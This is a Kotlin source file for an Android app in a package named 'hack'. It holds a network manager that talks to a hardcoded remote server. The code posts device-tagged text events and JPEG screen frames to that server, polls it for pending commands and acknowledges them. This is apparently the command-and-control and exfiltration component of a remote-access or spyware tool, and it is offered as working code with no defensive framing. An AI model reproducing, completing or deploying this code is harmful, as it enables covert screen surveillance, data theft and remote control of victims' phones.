package com.example.hack

import android.content.Context
import android.os.Build
import android.util.Log
import okhttp3.*
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.RequestBody.Companion.toRequestBody
import org.json.JSONArray
import org.json.JSONObject
import java.io.IOException
import java.util.concurrent.TimeUnit

object NetworkManager {
    private const val TAG = "NetworkManager"
    private const val PREFS_NAME = "hack_app_prefs"
    private const val PREF_SERVER_URL = "server_url"
    
    const val DEFAULT_SERVER_URL = "https://hack-server-ps1k.onrender.com"
    var serverUrl: String = DEFAULT_SERVER_URL
        private set

    private val client = OkHttpClient.Builder()
        .dispatcher(Dispatcher().apply {
            maxRequests = 64
            maxRequestsPerHost = 32
        })
        .connectTimeout(5, TimeUnit.SECONDS)
        .readTimeout(5, TimeUnit.SECONDS)
        .writeTimeout(5, TimeUnit.SECONDS)
        .build()

    private val JSON = "application/json; charset=utf-8".toMediaType()
    private val JPEG = "image/jpeg".toMediaType()

    fun init(context: Context) {
        val prefs = context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
        serverUrl = prefs.getString(PREF_SERVER_URL, DEFAULT_SERVER_URL) ?: DEFAULT_SERVER_URL
    }

    fun updateServerUrl(context: Context, url: String) {
        var formattedUrl = url.trim()
        if (!formattedUrl.startsWith("http://") && !formattedUrl.startsWith("https://")) {
            formattedUrl = "https://$formattedUrl"
        }
        if (formattedUrl.endsWith("/")) {
            formattedUrl = formattedUrl.substring(0, formattedUrl.length - 1)
        }
        serverUrl = formattedUrl
        context.getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE)
            .edit()
            .putString(PREF_SERVER_URL, serverUrl)
            .apply()
    }

    fun getDeviceId(): String {
        return "${Build.MANUFACTURER}_${Build.MODEL}"
    }

    fun checkConnection(callback: (Boolean) -> Unit) {
        val url = "$serverUrl/api/events"
        val request = Request.Builder().url(url).get().build()

        client.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                Log.e(TAG, "Connection check failed: ${e.message}")
                callback(false)
            }

            override fun onResponse(call: Call, response: Response) {
                response.use {
                    callback(it.isSuccessful)
                }
            }
        })
    }

    fun sendEvent(eventType: String, text: String, callback: ((Boolean) -> Unit)? = null) {
        val url = "$serverUrl/api/events"
        val payload = JSONObject().apply {
            put("deviceId", getDeviceId())
            put("eventType", eventType)
            put("text", text)
            put("timestamp", System.currentTimeMillis())
        }

        val requestBody = payload.toString().toRequestBody(JSON)
        val request = Request.Builder()
            .url(url)
            .post(requestBody)
            .build()

        client.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                Log.e(TAG, "Failed to send event to server: ${e.message}")
                callback?.invoke(false)
            }

            override fun onResponse(call: Call, response: Response) {
                response.use {
                    if (it.isSuccessful) {
                        Log.d(TAG, "Event sent successfully: $text")
                        callback?.invoke(true)
                    } else {
                        Log.e(TAG, "Server returned error: ${it.code}")
                        callback?.invoke(false)
                    }
                }
            }
        })
    }

    fun sendScreenFrame(jpegBytes: ByteArray) {
        val url = "$serverUrl/api/screen/frame?deviceId=${getDeviceId()}"
        val requestBody = jpegBytes.toRequestBody(JPEG)
        val request = Request.Builder()
            .url(url)
            .post(requestBody)
            .build()

        client.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                Log.e(TAG, "Failed to send screen frame: ${e.message}")
            }

            override fun onResponse(call: Call, response: Response) {
                response.use {}
            }
        })
    }

    fun fetchPendingCommandsSync(): List<JSONObject> {
        val url = "$serverUrl/api/commands?deviceId=${getDeviceId()}"
        val request = Request.Builder().url(url).get().build()
        return try {
            val response = client.newCall(request).execute()
            response.use {
                if (!it.isSuccessful) return emptyList()
                val responseData = it.body?.string() ?: ""
                val result = mutableListOf<JSONObject>()
                val array = JSONArray(responseData)
                for (i in 0 until array.length()) {
                    result.add(array.getJSONObject(i))
                }
                result
            }
        } catch (e: Exception) {
            Log.e(TAG, "Sync fetch error: ${e.message}")
            emptyList()
        }
    }

    fun acknowledgeCommandSync(commandId: String): Boolean {
        val url = "$serverUrl/api/commands/$commandId/ack"
        val requestBody = "".toRequestBody(JSON)
        val request = Request.Builder().url(url).post(requestBody).build()
        return try {
            val response = client.newCall(request).execute()
            response.use { it.isSuccessful }
        } catch (e: Exception) {
            Log.e(TAG, "Sync ack error: ${e.message}")
            false
        }
    }

    fun fetchPendingCommands(callback: (List<JSONObject>) -> Unit) {
        val url = "$serverUrl/api/commands?deviceId=${getDeviceId()}"
        val request = Request.Builder()
            .url(url)
            .get()
            .build()

        client.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                Log.e(TAG, "Failed to fetch commands: ${e.message}")
                callback(emptyList())
            }

            override fun onResponse(call: Call, response: Response) {
                response.use {
                    if (!it.isSuccessful) {
                        Log.e(TAG, "Server error on fetch commands: ${it.code}")
                        callback(emptyList())
                        return
                    }

                    val responseData = it.body?.string() ?: ""
                    val result = mutableListOf<JSONObject>()
                    try {
                        val array = JSONArray(responseData)
                        for (i in 0 until array.length()) {
                            result.add(array.getJSONObject(i))
                        }
                    } catch (e: Exception) {
                        Log.e(TAG, "Error parsing command response: ${e.message}")
                    }
                    callback(result)
                }
            }
        })
    }

    fun acknowledgeCommand(commandId: String, callback: ((Boolean) -> Unit)? = null) {
        val url = "$serverUrl/api/commands/$commandId/ack"
        val requestBody = "".toRequestBody(JSON)
        val request = Request.Builder()
            .url(url)
            .post(requestBody)
            .build()

        client.newCall(request).enqueue(object : Callback {
            override fun onFailure(call: Call, e: IOException) {
                Log.e(TAG, "Failed to acknowledge command $commandId: ${e.message}")
                callback?.invoke(false)
            }

            override fun onResponse(call: Call, response: Response) {
                response.use {
                    callback?.invoke(it.isSuccessful)
                }
            }
        })
    }
}
